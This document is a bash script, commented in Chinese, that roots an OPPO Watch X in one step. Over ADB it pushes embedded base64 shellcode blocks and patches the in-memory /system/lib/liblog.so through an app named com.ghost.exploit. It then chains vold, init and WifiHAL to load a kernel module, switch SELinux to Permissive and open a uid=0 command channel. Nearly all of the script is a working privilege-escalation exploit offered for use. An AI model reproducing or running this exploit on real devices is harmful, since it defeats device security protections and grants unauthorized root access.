#!/usr/bin/env bash
# ============================================================================
#  OPWW234 / OPPO Watch X (China) —— 一键临时 root
#
#  作用：把设备从 Enforcing + shell 状态，变成 Permissive + uid=0 的 root 通道
#  耗时：约 2 分钟（含一次重启）
#  持久性：全部是内存态，重启即回原厂，无任何分区写入
#
#  原理：见 docs/01-temp-root.md
#
#  用法：
#     ./onestep-root.sh                 # 自动检测设备
#     ./onestep-root.sh -s f531cb83     # 指定序列号
#     ./onestep-root.sh --no-reboot     # 跳过重启（设备已是干净页缓存时）
# ============================================================================
set -u

ADB="${ADB:-adb}"
SERIAL=""
DO_REBOOT=1

while [ $# -gt 0 ]; do
  case "$1" in
    -s) SERIAL="$2"; shift 2 ;;
    --no-reboot) DO_REBOOT=0; shift ;;
    -h|--help) sed -n '2,20p' "$0"; exit 0 ;;
    *) echo "unknown arg: $1"; exit 1 ;;
  esac
done

ADB_ARGS=""
[ -n "$SERIAL" ] && ADB_ARGS="-s $SERIAL"

say() { printf '\n\033[1;36m== %s ==\033[0m\n' "$*"; }
ok()  { printf '   \033[1;32m%s\033[0m\n' "$*"; }
bad() { printf '   \033[1;31m%s\033[0m\n' "$*"; }

a() { $ADB $ADB_ARGS shell "$@" 2>&1; }

# ---------------------------------------------------------------------------
# 0. 前置检查
# ---------------------------------------------------------------------------
say "0/7 前置检查"
DEV=$($ADB $ADB_ARGS get-state 2>/dev/null || true)
if [ "$DEV" != "device" ]; then
  bad "设备未连接或未授权（adb get-state = '$DEV'）"
  echo "   请确认：USB 已连接、已开启 USB 调试、已授权本机"
  exit 1
fi
ok "设备已连接"

UP=$(a 'cat /proc/uptime' | awk '{print int($1)}')
ok "uptime = ${UP}s"

H1=$(a 'dd if=/system/lib/liblog.so bs=1 skip=16228 count=4 2>/dev/null | od -An -tx1' | tr -d ' \n')
ok "liblog[0x3f64] = $H1"
if [ "$H1" != "81b00546" ]; then
  bad "liblog 已被修改过（期望 81b00546）。需要先重启恢复干净页缓存。"
  if [ "$DO_REBOOT" = "1" ]; then
    echo "   正在重启..."
    $ADB $ADB_ARGS reboot
    sleep 25
    for i in $(seq 1 40); do
      st=$($ADB $ADB_ARGS get-state 2>/dev/null || true)
      [ "$st" = "device" ] && { sleep 12; break; }
      sleep 5
    done
    H1=$(a 'dd if=/system/lib/liblog.so bs=1 skip=16228 count=4 2>/dev/null | od -An -tx1' | tr -d ' \n')
    ok "重启后 liblog[0x3f64] = $H1"
  else
    exit 1
  fi
fi

# ---------------------------------------------------------------------------
# 1. 部署 39 个 16 字节块（内嵌 base64，脚本自包含）
# ---------------------------------------------------------------------------
say "1/7 部署 payload 块"
WORK=/data/local/tmp/_zy_blk
a "rm -rf $WORK; mkdir -p $WORK" >/dev/null

TMPD=$(mktemp -d)
trap 'rm -rf "$TMPD"' EXIT

# 块数据由 build.sh 生成并嵌入此处
cat > "$TMPD/blocks.b64" <<'__BLOCKS_EOF__'
h1:BfBOuwbwwu0ERmhoJmgEKA==
h3:APCVu4KwBkZAaAAoQtRlSw==
p00:gbAFRhC0r/IIA0P2fFxjRA==
p01:nEboaAAoAPAkgAF4VylA8A==
p02:IIBBeGkpQPAcgIF4ZilA8A==
p03:GIDBeGkpQPAUgAF5SClA8A==
p04:EIAP8nwRACIAIEDyQhcA3w==
p05:BEYgRg/yZREAIkDyexcA3w==
p06:XOCc+BAQATGM+BAQQCkA8g==
p07:VYAvoQAiACBA8kIXAN8AKA==
p08:wPJMgARGYUYQIgMnAN8gRg==
p09:BicA35z4DCB2KgDwBYBpKg==
p10:APAagADwOrgP8pcBAiIAIA==
p11:QPJCFwDfA0YP8psBAiIAIA==
p12:QPJCFwDfBEYgRkT2AEEaRg==
p13:NicA3wDwkLgP8nsAIqEP8g==
p14:nQIBIwAkFScA3wC/AL8RIA==
p15:ACF4JwDfAChA8BCAg7AP8g==
p16:mQAAkCigAZAAIAKQD/KJAA==
p17:aUYAIgsnAN8BJwDfELwEow==
p18:RfLLfMDyAAyj6wwDGEcAvw==
p19:L3Byb2Mvc2VsZi9jbWRsaQ==
p20:bmUAL2RhdGEvbWVkaWEvMA==
p21:L20uaW1nAC9kZXYvYmxvYw==
p22:ay9sb29wMAAvdmVuZG9yLw==
p23:bGliL21lZGlhY2FzAGV4dA==
p24:NAAvZGF0YS9sb2NhbC90bQ==
p25:cC9rAAAAAAAAL3N5c3RlbQ==
p26:L2Jpbi9zaAAvZGF0YS9sbw==
p27:Y2FsL3RtcC9yLnNoAAD//w==
s00:D/IUAA/yKgEAIkHyAAMAJA==
s01:FScA3//3b78vZGF0YS9sbw==
s02:Y2FsL3RtcC9hZGJkX3Jvbw==
s03:dAAvYXBleC9jb20uYW5kcg==
s04:b2lkLmFkYmQvYmluL2FkYg==
s05:ZAA4RgHwtugGRs3pAUB4HA==
g00:L3ZlbmRvci9saWIvbWVkaQ==
g01:YWNhcy9rAAAAAAAAAAAAAA==
__BLOCKS_EOF__

COUNT=0
while IFS=: read -r name b64; do
  [ -z "$name" ] && continue
  printf '%s' "$b64" | base64 -d > "$TMPD/$name" 2>/dev/null
  $ADB $ADB_ARGS push "$TMPD/$name" "$WORK/$name" >/dev/null 2>&1
  COUNT=$((COUNT+1))
done < "$TMPD/blocks.b64"
ok "已推送 $COUNT 个块"

REMOTE=$(( $(a "ls $WORK | wc -l") ))
[ "$REMOTE" -eq "$COUNT" ] && ok "远端确认 $REMOTE 个" || bad "远端数量 $REMOTE != $COUNT"

# ---------------------------------------------------------------------------
# 2. 生成写入清单
# ---------------------------------------------------------------------------
say "2/7 生成写入清单（39 行）"
MAN=/data/local/tmp/_zy_writes.txt
: > "$TMPD/manifest.txt"
# g00/g01 必须同时写在 0xa7c4（payload 实际读取处）和 0x97c4（兼容旧版）
echo "0xa7c4 /system/lib/liblog.so g00" >> "$TMPD/manifest.txt"
echo "0xa7d4 /system/lib/liblog.so g01" >> "$TMPD/manifest.txt"
echo "0x97c4 /system/lib/liblog.so g00" >> "$TMPD/manifest.txt"
echo "0x97d4 /system/lib/liblog.so g01" >> "$TMPD/manifest.txt"
echo "0x9600 /system/lib/liblog.so h3" >> "$TMPD/manifest.txt"
i=0
while [ $i -le 27 ]; do
  printf "0x%x /system/lib/liblog.so p%02d\n" $((0x9604 + i*16)) $i >> "$TMPD/manifest.txt"
  i=$((i+1))
done
i=0
while [ $i -le 5 ]; do
  printf "0x%x /system/lib/liblog.so s%02d\n" $((0x97fc + i*16)) $i >> "$TMPD/manifest.txt"
  i=$((i+1))
done
$ADB $ADB_ARGS push "$TMPD/manifest.txt" "$MAN" >/dev/null 2>&1
LINES=$(a "wc -l < $MAN" | tr -d ' \r')
ok "清单 $LINES 行"
[ "$LINES" -eq 39 ] || { bad "清单行数不对"; exit 1; }

# ---------------------------------------------------------------------------
# 3. 第一阶段：写入 39 块（不含 h1）
# ---------------------------------------------------------------------------
say "3/7 写入 39 块（h1 之外）"
a "am force-stop com.ghost.exploit; pm clear com.ghost.exploit" >/dev/null
a "dd if=/dev/zero of=/data/local/tmp/_ts_pid bs=1 count=4 2>/dev/null"
a "printf '\\120\\000\\000\\000' > /data/local/tmp/_chunk_idx"
a "chmod 666 $WORK/* $MAN"

a "am start -n com.ghost.exploit/.MainActivity" >/dev/null
echo "   等待 payload 写入（26s）..."
sleep 26

CHK1=$(a 'dd if=/system/lib/liblog.so bs=1 skip=42948 count=16 2>/dev/null | od -An -tx1' | tr -d ' \n')
CHK2=$(a 'dd if=/system/lib/liblog.so bs=1 skip=38400 count=8 2>/dev/null | od -An -tx1' | tr -d ' \n')
if [ "$CHK1" = "2f76656e646f722f6c69622f6d656469" ]; then
  ok "0xa7c4 = '/vendor/lib/medi'  ✓"
else
  bad "0xa7c4 = $CHK1 （期望 2f76656e646f722f6c69622f6d656469）"
fi
if [ "$CHK2" = "00f095bb81b00546" ]; then
  ok "0x9600 = h3 入口  ✓"
else
  bad "0x9600 = $CHK2 （期望 00f095bb81b00546）"
fi

# ---------------------------------------------------------------------------
# 4. 第二阶段：激活 h1（必须单独写，否则半写状态会崩内核）
# ---------------------------------------------------------------------------
say "4/7 激活 h1（入口跳转）"
H1B64=$(grep '^h1:' "$TMPD/blocks.b64" | cut -d: -f2)
printf '%s' "$H1B64" | base64 -d > "$TMPD/h1only"
$ADB $ADB_ARGS push "$TMPD/h1only" /data/local/tmp/_zy_h1 >/dev/null 2>&1
a "printf '0x3f64 /system/lib/liblog.so h1\n' > $MAN"
a "chmod 666 $MAN /data/local/tmp/_zy_h1"
# 把 h1 内容作为块文件放进工作目录，保持清单格式一致
a "cp /data/local/tmp/_zy_h1 $WORK/h1"

a "am force-stop com.ghost.exploit; am start -n com.ghost.exploit/.MainActivity" >/dev/null
echo "   等待 hook 激活（14s）..."
sleep 14

H1NOW=$(a 'dd if=/system/lib/liblog.so bs=1 skip=16228 count=4 2>/dev/null | od -An -tx1' | tr -d ' \n')
if [ "$H1NOW" = "05f04ebb" ]; then
  ok "0x3f64 = 05f04ebb  hook 已激活  ✓"
else
  bad "0x3f64 = $H1NOW （期望 05f04ebb）"
  echo "   hook 未生效，后续步骤会失败。建议重启重试。"
  exit 1
fi

# ---------------------------------------------------------------------------
# 5. 触发 vold 绑定 loop0，再让 init 挂载
# ---------------------------------------------------------------------------
say "5/7 vold → init（挂载 mediacas）"
a "logcat -c" >/dev/null 2>&1
a "sm fstrim" >/dev/null 2>&1
echo "   等待 vold 处理（5s）..."
sleep 5
DISK=$(a "logcat -d 2>/dev/null | grep -c 'Disk at 7:0 changed'")
if [ "${DISK:-0}" -ge 1 ]; then
  ok "vold 已绑定 loop0（Disk at 7:0 changed）"
else
  bad "未见 'Disk at 7:0 changed'，loop0 可能未绑定"
fi

a "setprop persist.zy.trig 1" >/dev/null 2>&1
echo "   等待 init 挂载（5s）..."
sleep 5
MC=$(a "mount | grep -c mediacas")
if [ "${MC:-0}" -ge 1 ]; then
  ok "mediacas 已挂载"
  a "ls /vendor/lib/mediacas"
else
  bad "mediacas 未挂载 —— init 分支是一次性的，本次开机已烧毁，需重启"
fi

# ---------------------------------------------------------------------------
# 6. 触发 WifiHAL 加载 dfselperm
# ---------------------------------------------------------------------------
say "6/7 WifiHAL → finit_module"
for i in 1 2 3 4 5; do
  a "dumpsys wifi" >/dev/null 2>&1
  sleep 5
  if [ "$(a 'grep -c dfselperm /proc/modules' | tr -d ' \r')" != "0" ]; then
    break
  fi
  a "svc wifi disable; svc wifi enable" >/dev/null 2>&1
  sleep 4
done

# ---------------------------------------------------------------------------
# 7. 验证并建立 root 通道
# ---------------------------------------------------------------------------
say "7/7 验证"
ENF=$(a 'getenforce' | tr -d ' \r')
MOD=$(a 'grep dfselperm /proc/modules')
if [ "$ENF" = "Permissive" ]; then
  ok "getenforce = Permissive"
else
  bad "getenforce = $ENF（期望 Permissive）"
fi
if [ -n "$MOD" ]; then
  ok "模块已加载：$MOD"
else
  bad "dfselperm 未加载"
fi

# 重建 root 通道
a "rm -f /data/local/tmp/.dfr/lock /data/local/tmp/.dfr/cmd /data/local/tmp/.dfr/out" >/dev/null 2>&1
a "cmd package compile -m speed-profile -f com.ghost.exploit" >/dev/null 2>&1
echo "   等待 root 实例（8s）..."
sleep 8
a "echo 'id' > /data/local/tmp/.dfr/cmd" >/dev/null 2>&1
sleep 6
WHO=$(a 'cat /data/local/tmp/.dfr/out' | head -1)

echo
if echo "$WHO" | grep -q 'uid=0'; then
  ok "root 通道就绪"
  echo "   $WHO"
  echo
  echo "   用法："
  echo "     adb shell \"echo '你的命令' > /data/local/tmp/.dfr/cmd\""
  echo "     sleep 5"
  echo "     adb shell 'cat /data/local/tmp/.dfr/out'"
else
  bad "root 通道未就绪：$WHO"
  echo "   若显示 uid=2000(shell)，说明 lock 被 shell 实例占住："
  echo "     adb shell 'pkill -f r.sh; rm -rf /data/local/tmp/.dfr'"
  echo "     adb shell 'cmd package compile -m speed-profile -f com.ghost.exploit'"
fi

say "完成"
echo "  重启后一切恢复原厂（内存态，无分区写入）"
